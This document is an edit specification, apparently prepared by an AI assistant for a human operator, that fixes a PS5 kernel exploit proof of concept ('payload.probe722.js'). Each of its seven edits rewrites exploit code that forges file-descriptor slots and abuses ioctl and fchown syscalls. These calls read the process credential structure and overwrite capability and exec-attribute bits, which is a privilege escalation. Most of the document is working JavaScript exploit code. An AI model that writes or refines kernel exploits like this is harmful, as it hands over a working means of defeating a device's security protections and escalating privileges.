# probe722 — jit_read / jit_write live-slot rewrite (edit spec)

**Target:** `galberik-userland/document/en/ps5/src/poc/payload.probe722.js`
**Status:** static analysis only — operator applies & tests. Validated: all 7 anchors unique against the live file, full-file `node --check` exit 0 after applying.

## Root cause (confirmed)
Post-remap (R>=20) the forged-fd ioctl/syscall-123 primitive is live **only on slots 36-39 (reads, ioctl `0x4004a101`) and slot 40 (writes, syscall 123 fchown)**, because every post-remap phase re-forges exactly those slots via its own `p722PushSrc`+GC-submit immediately before use (see `read_copypte` L835-847 → slots 36-39, `raMap` L725 → slot 40, `jit_cred` L894-903 → slots 36/37).

The broken `jit_read` forged slots 7/8/9/17/18 and `jit_write` forged 20/21 — those are never re-forged after R15, so their fops are stale and every ioctl/fchown returns **ENOTTY (25)**.

## Fix shape
A single ROP batch = one GC-submit = one forge event; a submit forges all slots written into `srcBuf`, and a read-ioctl slot is valid **only** for the target its immediately-preceding submit forged. So each primitive is split into forge+use **sub-batches** driven by a sub-step field, exactly like `jit_exec`/`q.jxStep`:

- **`jit_read`** reads 5 dwords (cred+0x68/0x6c/0x80/0x84/0x88). Max 4 read slots (36-39) per submit → **2 sub-batches** (`q.jrStep` `a`→`b`):
  - `a`: forge 36→+0x68, 37→+0x6c, 38→+0x80, 39→+0x84; read 4.
  - `b`: forge 36→+0x88; read 1.
- **`jit_write`** writes 2 fchown targets (one target per submit) + reads back → **3 sub-batches** (`q.jwStep` `w1`→`w2`→`rb`):
  - `w1`: forge 40→(cred+0x68)-0x14; fchown writes caps1 `[jwC1Lo, jwC1Hi|0x60000000]`.
  - `w2`: forge 40→(cred+0x82)-0x14; fchown writes the unaligned attr qword `[jwA82|0x80, jwA86]`.
  - `rb`: forge 36→+0x6c, 37→+0x80, 38→proc+0x40, 39→proc+0x44; read back hi/attr/cred-ptr, plus the `close(-1)`/`jitshm` precondition probes.

All bit math (`caps1.hi |= 0x60000000`; attr `0x82 |= 0x80` via the a80/a84/a88 reconstruction), the `jitOut` layout, and the `P722JX1`/`P722JX2` beacons are preserved byte-for-byte. Two lightweight progress beacons (`P722JRA`, `P722JWA`/`P722JWB`) are added for sub-batch visibility. `jit_exec` is unchanged (it uses no forged fds).

---

## Edit 1 — state init (add sub-step fields)
Anchor: the `q.jxStep = ''…` reset line in `poc_reset` (L393).

### BEFORE
```js
  q.jxStep = ''; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = 0; q.jxRwAddr = 0; q.jxWrote = false; q.jxEax = 0; q.jxOk = false;
```
### AFTER
```js
  q.jxStep = ''; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = 0; q.jxRwAddr = 0; q.jxWrote = false; q.jxEax = 0; q.jxOk = false;
  q.jrStep = 'a'; q.jrRdA = [-1, -1, -1, -1]; q.jwStep = 'w1';
```

---

## Edit 2 — `jit_read` builder (L907-927)

### BEFORE
```js
    } else if (q.phase === 'jit_read') {
      try {
        const cur = read_buffer(q.srcBuf, P722_SZ);
        const np = new Uint8Array(P722_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p722PutU64(np, q.slotOffs[7], BigInt.asUintN(64, lc + 0x68n - 0xbcn));
        p722PutU64(np, q.slotOffs[8], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
        p722PutU64(np, q.slotOffs[9], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
        p722PutU64(np, q.slotOffs[17], BigInt.asUintN(64, lc + 0x84n - 0xbcn));
        p722PutU64(np, q.slotOffs[18], BigInt.asUintN(64, lc + 0x88n - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p722PushSrc(q, calls, q.srcBuf, 'jr');
      calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
      calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jrCmdR'));
      calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
      calls.push(p722S(240, [q.sleep50, 0], 'jrSleep'));
      calls.push(p722S(54, [q.hitFd + 7, 0x4004a101, q.jitOut + 0x08], 'jrC1Lo'));
      calls.push(p722S(54, [q.hitFd + 8, 0x4004a101, q.jitOut + 0x0c], 'jrC1Hi'));
      calls.push(p722S(54, [q.hitFd + 9, 0x4004a101, q.jitOut + 0x10], 'jrA80'));
      calls.push(p722S(54, [q.hitFd + 17, 0x4004a101, q.jitOut + 0x14], 'jrA84'));
      calls.push(p722S(54, [q.hitFd + 18, 0x4004a101, q.jitOut + 0x18], 'jrA88'));
```
### AFTER
```js
    } else if (q.phase === 'jit_read') {
      // Post-remap the ONLY live forged read slots are 36-39 (ioctl 0x4004a101), re-forged by this
      // phase's own submit (slots 7/8/9/17/18 go stale after R15 -> ENOTTY). Read the 5 cred dwords
      // in two forge+read sub-batches (max 4 read slots per submit), modeled on read_copypte.
      const lc = q.liveCred;
      if (q.jrStep === 'a') {
        try {
          const cur = read_buffer(q.srcBuf, P722_SZ);
          const np = new Uint8Array(P722_SZ); np.set(cur, 0);
          p722PutU64(np, q.slotOffs[36], BigInt.asUintN(64, lc + 0x68n - 0xbcn));
          p722PutU64(np, q.slotOffs[37], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
          p722PutU64(np, q.slotOffs[38], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
          p722PutU64(np, q.slotOffs[39], BigInt.asUintN(64, lc + 0x84n - 0xbcn));
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p722PushSrc(q, calls, q.srcBuf, 'jr');
        calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
        calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jrCmdR'));
        calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
        calls.push(p722S(240, [q.sleep50, 0], 'jrSleep'));
        calls.push(p722S(54, [q.hitFd + 36, 0x4004a101, q.jitOut + 0x08], 'jrC1Lo'));
        calls.push(p722S(54, [q.hitFd + 37, 0x4004a101, q.jitOut + 0x0c], 'jrC1Hi'));
        calls.push(p722S(54, [q.hitFd + 38, 0x4004a101, q.jitOut + 0x10], 'jrA80'));
        calls.push(p722S(54, [q.hitFd + 39, 0x4004a101, q.jitOut + 0x14], 'jrA84'));
      } else {
        try {
          const cur = read_buffer(q.srcBuf, P722_SZ);
          const np = new Uint8Array(P722_SZ); np.set(cur, 0);
          p722PutU64(np, q.slotOffs[36], BigInt.asUintN(64, lc + 0x88n - 0xbcn));
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p722PushSrc(q, calls, q.srcBuf, 'jr');
        calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jrCmdW'));
        calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jrCmdR'));
        calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jrSubmit'));
        calls.push(p722S(240, [q.sleep50, 0], 'jrSleep'));
        calls.push(p722S(54, [q.hitFd + 36, 0x4004a101, q.jitOut + 0x18], 'jrA88'));
      }
```

---

## Edit 3 — `jit_write` builder (L929-953)

### BEFORE
```js
    } else if (q.phase === 'jit_write') {
      try {
        const cur = read_buffer(q.srcBuf, P722_SZ);
        const np = new Uint8Array(P722_SZ); np.set(cur, 0);
        const lc = q.liveCred;
        p722PutU64(np, q.slotOffs[20], BigInt.asUintN(64, lc + 0x68n - 0x14n));
        p722PutU64(np, q.slotOffs[21], BigInt.asUintN(64, lc + 0x82n - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p722PushSrc(q, calls, q.srcBuf, 'jw');
      calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
      calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jwCmdR'));
      calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
      calls.push(p722S(240, [q.sleep50, 0], 'jwSleep'));
      const jwC1Lo = q.jitC1Lo >>> 0;
      const jwC1Hi = ((q.jitC1Hi >>> 0) | 0x60000000) >>> 0;
      const jwA82 = ((((q.jitA80 >>> 0) >>> 16) | (((q.jitA84 >>> 0) & 0xffff) << 16)) | 0x80) >>> 0;
      const jwA86 = (((q.jitA84 >>> 0) >>> 16) | (((q.jitA88 >>> 0) & 0xffff) << 16)) >>> 0;
      calls.push(p722S(123, [q.hitFd + 20, jwC1Lo, jwC1Hi], 'jwW1'));
      calls.push(p722S(123, [q.hitFd + 21, jwA82, jwA86], 'jwW2'));
      calls.push(p722S(54, [q.hitFd + 8, 0x4004a101, q.jitOut + 0x20], 'jwRbHi'));
      calls.push(p722S(54, [q.hitFd + 9, 0x4004a101, q.jitOut + 0x24], 'jwRbA80'));
      calls.push(p722S(54, [q.hitFd + 36, 0x4004a101, q.jitOut + 0x28], 'jwRbPcLo'));
      calls.push(p722S(54, [q.hitFd + 37, 0x4004a101, q.jitOut + 0x2c], 'jwRbPcHi'));
      calls.push(p722S(6, [-1], 'jwCal'));
      calls.push(p722S(533, [0, 0x4000, 7], 'jwJit'));
```
### AFTER
```js
    } else if (q.phase === 'jit_write') {
      // Post-remap the ONLY live forged write slot is 40 (syscall 123 fchown), re-forged by this
      // phase's own submit (slots 20/21 go stale after R15 -> ENOTTY). One fchown target per submit:
      // w1 writes caps1 (cred+0x68), w2 writes the attr qword (cred+0x82), rb reads back via 36-39.
      const lc = q.liveCred;
      if (q.jwStep === 'w1') {
        try {
          const cur = read_buffer(q.srcBuf, P722_SZ);
          const np = new Uint8Array(P722_SZ); np.set(cur, 0);
          p722PutU64(np, q.slotOffs[40], BigInt.asUintN(64, lc + 0x68n - 0x14n));
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p722PushSrc(q, calls, q.srcBuf, 'jw');
        calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
        calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jwCmdR'));
        calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
        calls.push(p722S(240, [q.sleep50, 0], 'jwSleep'));
        const jwC1Lo = q.jitC1Lo >>> 0;
        const jwC1Hi = ((q.jitC1Hi >>> 0) | 0x60000000) >>> 0;
        calls.push(p722S(123, [q.hitFd + 40, jwC1Lo, jwC1Hi], 'jwW1'));
      } else if (q.jwStep === 'w2') {
        try {
          const cur = read_buffer(q.srcBuf, P722_SZ);
          const np = new Uint8Array(P722_SZ); np.set(cur, 0);
          p722PutU64(np, q.slotOffs[40], BigInt.asUintN(64, lc + 0x82n - 0x14n));
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p722PushSrc(q, calls, q.srcBuf, 'jw');
        calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
        calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jwCmdR'));
        calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
        calls.push(p722S(240, [q.sleep50, 0], 'jwSleep'));
        const jwA82 = ((((q.jitA80 >>> 0) >>> 16) | (((q.jitA84 >>> 0) & 0xffff) << 16)) | 0x80) >>> 0;
        const jwA86 = (((q.jitA84 >>> 0) >>> 16) | (((q.jitA88 >>> 0) & 0xffff) << 16)) >>> 0;
        calls.push(p722S(123, [q.hitFd + 40, jwA82, jwA86], 'jwW2'));
      } else {
        try {
          const cur = read_buffer(q.srcBuf, P722_SZ);
          const np = new Uint8Array(P722_SZ); np.set(cur, 0);
          p722PutU64(np, q.slotOffs[36], BigInt.asUintN(64, lc + 0x6cn - 0xbcn));
          p722PutU64(np, q.slotOffs[37], BigInt.asUintN(64, lc + 0x80n - 0xbcn));
          p722PutU64(np, q.slotOffs[38], BigInt.asUintN(64, q.curProc + 0x40n - 0xbcn));
          p722PutU64(np, q.slotOffs[39], BigInt.asUintN(64, q.curProc + 0x44n - 0xbcn));
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p722PushSrc(q, calls, q.srcBuf, 'jw');
        calls.push(p722S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
        calls.push(p722S(3, [q.sv1, P722_CMD, 0x1c], 'jwCmdR'));
        calls.push(p722S(54, [q.gcFd, P722_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
        calls.push(p722S(240, [q.sleep50, 0], 'jwSleep'));
        calls.push(p722S(54, [q.hitFd + 36, 0x4004a101, q.jitOut + 0x20], 'jwRbHi'));
        calls.push(p722S(54, [q.hitFd + 37, 0x4004a101, q.jitOut + 0x24], 'jwRbA80'));
        calls.push(p722S(54, [q.hitFd + 38, 0x4004a101, q.jitOut + 0x28], 'jwRbPcLo'));
        calls.push(p722S(54, [q.hitFd + 39, 0x4004a101, q.jitOut + 0x2c], 'jwRbPcHi'));
        calls.push(p722S(6, [-1], 'jwCal'));
        calls.push(p722S(533, [0, 0x4000, 7], 'jwJit'));
      }
```

**Note on `w2` attr write alignment:** slot 40 is forged to `(cred+0x82)-0x14` so the 8-byte fchown deposit (uid@+0, gid@+4) lands at `cred+0x82`, identical to the raMap `copyPTEAddr-0x14` convention (L716). `jwA82|0x80` sets the exec bit at byte `0x82`; `jwA86` carries the upper 4 bytes (0x86..0x89) rebuilt from a84/a88 — byte-for-byte the original math, now routed through the live slot.

---

## Edit 4 — `jit_read` done-handler (L1669-1686)

### BEFORE
```js
    if (ph === 'jit_read') {
      const err = p722ReadErrno(v, q);
      let c1lo = -1, c1hi = -1, a80 = -1, a84 = -1, a88 = -1;
      try {
        const b = read_memory(q.jitOut + 0x08, 20, 'P722JR');
        c1lo = p722U32(b, 0); c1hi = p722U32(b, 4); a80 = p722U32(b, 8);
        a84 = p722U32(b, 12); a88 = p722U32(b, 16);
      } catch (e) {}
      q.jitC1Lo = c1lo; q.jitC1Hi = c1hi; q.jitA80 = a80; q.jitA84 = a84; q.jitA88 = a88;
      const rds = [rv('jrC1Lo'), rv('jrC1Hi'), rv('jrA80'), rv('jrA84'), rv('jrA88')];
      q.jitLeakOk = (rds.every((x) => x === 0) && c1lo >= 0 && c1hi >= 0 && a80 >= 0 && a84 >= 0 && a88 >= 0);
      const b6f = (c1hi >>> 24) & 0xff, b82 = (a80 >>> 16) & 0xff;
      if (q.jitLeakOk) { q.phase = 'jit_write'; }
      else { q.jitDone = true; q.phase = 'cleanup'; }
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p722Sync('P722JX1', `cred=0x${q.liveCred.toString(16)}|caps1=0x${hx(c1hi, 8)}${hx(c1lo, 8)}|bit61=${(b6f & 0x20) ? 1 : 0}|bit62=${(b6f & 0x40) ? 1 : 0}|a80=0x${hx(a80, 8)}|b82=0x${hx(b82, 2)}|exec80=${(b82 & 0x80) ? 1 : 0}|rd=${rds.join(',')}|leakOk=${q.jitLeakOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
```
### AFTER
```js
    if (ph === 'jit_read') {
      const err = p722ReadErrno(v, q);
      if (q.jrStep === 'a') {
        // Sub-batch A: caps1.lo/.hi (cred+0x68/0x6c) + a80/a84 (cred+0x80/0x84) via slots 36-39.
        let c1lo = -1, c1hi = -1, a80 = -1, a84 = -1;
        try {
          const b = read_memory(q.jitOut + 0x08, 16, 'P722JRA');
          c1lo = p722U32(b, 0); c1hi = p722U32(b, 4); a80 = p722U32(b, 8); a84 = p722U32(b, 12);
        } catch (e) {}
        q.jitC1Lo = c1lo; q.jitC1Hi = c1hi; q.jitA80 = a80; q.jitA84 = a84;
        q.jrRdA = [rv('jrC1Lo'), rv('jrC1Hi'), rv('jrA80'), rv('jrA84')];
        q.jrStep = 'b';
        p722Sync('P722JRA', `c1lo=0x${(c1lo >>> 0).toString(16)}|c1hi=0x${(c1hi >>> 0).toString(16)}|a80=0x${(a80 >>> 0).toString(16)}|a84=0x${(a84 >>> 0).toString(16)}|rd=${q.jrRdA.join(',')}|err=${err}`);
        return false;
      }
      // Sub-batch B: a88 (cred+0x88) via slot 36, then the full leak verdict (rds across both batches).
      let a88 = -1;
      try { const b = read_memory(q.jitOut + 0x18, 4, 'P722JRB'); a88 = p722U32(b, 0); } catch (e) {}
      q.jitA88 = a88;
      const c1lo = q.jitC1Lo, c1hi = q.jitC1Hi, a80 = q.jitA80, a84 = q.jitA84;
      const rds = [q.jrRdA[0], q.jrRdA[1], q.jrRdA[2], q.jrRdA[3], rv('jrA88')];
      q.jitLeakOk = (rds.every((x) => x === 0) && c1lo >= 0 && c1hi >= 0 && a80 >= 0 && a84 >= 0 && a88 >= 0);
      const b6f = (c1hi >>> 24) & 0xff, b82 = (a80 >>> 16) & 0xff;
      if (q.jitLeakOk) { q.phase = 'jit_write'; q.jwStep = 'w1'; }
      else { q.jitDone = true; q.phase = 'cleanup'; }
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p722Sync('P722JX1', `cred=0x${q.liveCred.toString(16)}|caps1=0x${hx(c1hi, 8)}${hx(c1lo, 8)}|bit61=${(b6f & 0x20) ? 1 : 0}|bit62=${(b6f & 0x40) ? 1 : 0}|a80=0x${hx(a80, 8)}|b82=0x${hx(b82, 2)}|exec80=${(b82 & 0x80) ? 1 : 0}|rd=${rds.join(',')}|leakOk=${q.jitLeakOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
```

---

## Edit 5 — `jit_write` done-handler head (L1687-1696)
Only the handler **head** changes (add the `w1`/`w2` early returns and source `w1`/`w2` from stored fields). Everything from `const pc = …` onward (the `P722JX2` beacon, bit checks, `jit_exec` transition) is **unchanged**.

### BEFORE
```js
    if (ph === 'jit_write') {
      const err = p722ReadErrno(v, q);
      let hb = -1, ab = -1, pcLo = -1, pcHi = -1;
      try {
        const b = read_memory(q.jitOut + 0x20, 16, 'P722JW');
        hb = p722U32(b, 0); ab = p722U32(b, 4); pcLo = p722U32(b, 8); pcHi = p722U32(b, 12);
      } catch (e) {}
      q.jitC1HiBack = hb; q.jitA80Back = ab;
      const w1 = rv('jwW1'), w2 = rv('jwW2'), cal = rv('jwCal'), jit = rv('jwJit');
      q.jitW1Ret = w1; q.jitW2Ret = w2; q.jitCal = cal; q.jitRet = jit; q.jitErr = err;
```
### AFTER
```js
    if (ph === 'jit_write') {
      const err = p722ReadErrno(v, q);
      if (q.jwStep === 'w1') {
        q.jitW1Ret = rv('jwW1');
        q.jwStep = 'w2';
        p722Sync('P722JWA', `step=w1|w1=${q.jitW1Ret}|err=${err}`);
        return false;
      }
      if (q.jwStep === 'w2') {
        q.jitW2Ret = rv('jwW2');
        q.jwStep = 'rb';
        p722Sync('P722JWB', `step=w2|w2=${q.jitW2Ret}|err=${err}`);
        return false;
      }
      let hb = -1, ab = -1, pcLo = -1, pcHi = -1;
      try {
        const b = read_memory(q.jitOut + 0x20, 16, 'P722JW');
        hb = p722U32(b, 0); ab = p722U32(b, 4); pcLo = p722U32(b, 8); pcHi = p722U32(b, 12);
      } catch (e) {}
      q.jitC1HiBack = hb; q.jitA80Back = ab;
      const w1 = q.jitW1Ret, w2 = q.jitW2Ret, cal = rv('jwCal'), jit = rv('jwJit');
      q.jitCal = cal; q.jitRet = jit; q.jitErr = err;
```

---

## Edit 6 — transition into `jit_read` from `verify` (L1651)
### BEFORE
```js
        q.jxStep = ''; q.phase = q.liveCredOk ? 'jit_read' : 'jit_cred';
```
### AFTER
```js
        q.jxStep = ''; q.jrStep = 'a'; q.phase = q.liveCredOk ? 'jit_read' : 'jit_cred';
```

---

## Edit 7 — transition into `jit_read` from `jit_cred` (L1664)
### BEFORE
```js
      if (q.liveCredOk) { q.phase = 'jit_read'; }
```
### AFTER
```js
      if (q.liveCredOk) { q.phase = 'jit_read'; q.jrStep = 'a'; }
```

---

## Why this works (trace)
1. **Reads land.** Each `jit_read` sub-batch issues `p722PushSrc`+`sv0 cmdW`+`sv1 cmdR`+`gcFd submit`+`sleep50` **before** the ioctls against `hitFd+36..39` — the exact live sequence `read_copypte` (L835-847) and `jit_cred` (L894-903) use successfully post-remap. Slots 36-39 are re-forged to the cred dwords for this submit only, so `ioctl 0x4004a101` returns 0 instead of ENOTTY.
2. **Writes land.** Each `jit_write` write sub-batch re-forges slot 40 to `writeTarget-0x14` and then `fchown`s via `hitFd+40` — identical to the proven `raMap`/`vpMap` write path (L716-725, L1476-1482). One target per submit respects the single-forge-per-submit rule.
3. **Readback + preconditions** share the final `rb` submit via slots 36-39 (live) and the fd-free `close(-1)`/`jitshm(533)` probes, feeding the unchanged `P722JX2` logic.
4. **jitOut layout preserved:** A→`+0x08/+0x0c/+0x10/+0x14`, B→`+0x18`, readback→`+0x20/+0x24/+0x28/+0x2c`; the done-handler `read_memory` offsets are byte-identical to the originals.
5. **Beacons preserved:** `P722JX1` (leak verdict) and `P722JX2` (write verdict) fire exactly once per attempt, from the final sub-batch of each phase, with identical field layout. `jit_exec` is untouched.

## Verification performed
- Grep-verified every BEFORE block is a unique match against the live file (7/7 unique).
- Applied all 7 edits to a scratch copy and ran `node --check` → **exit 0, no diagnostics**.
- Static only; the live `payload.probe722.js` was **not** modified. Operator applies and tests on-console.
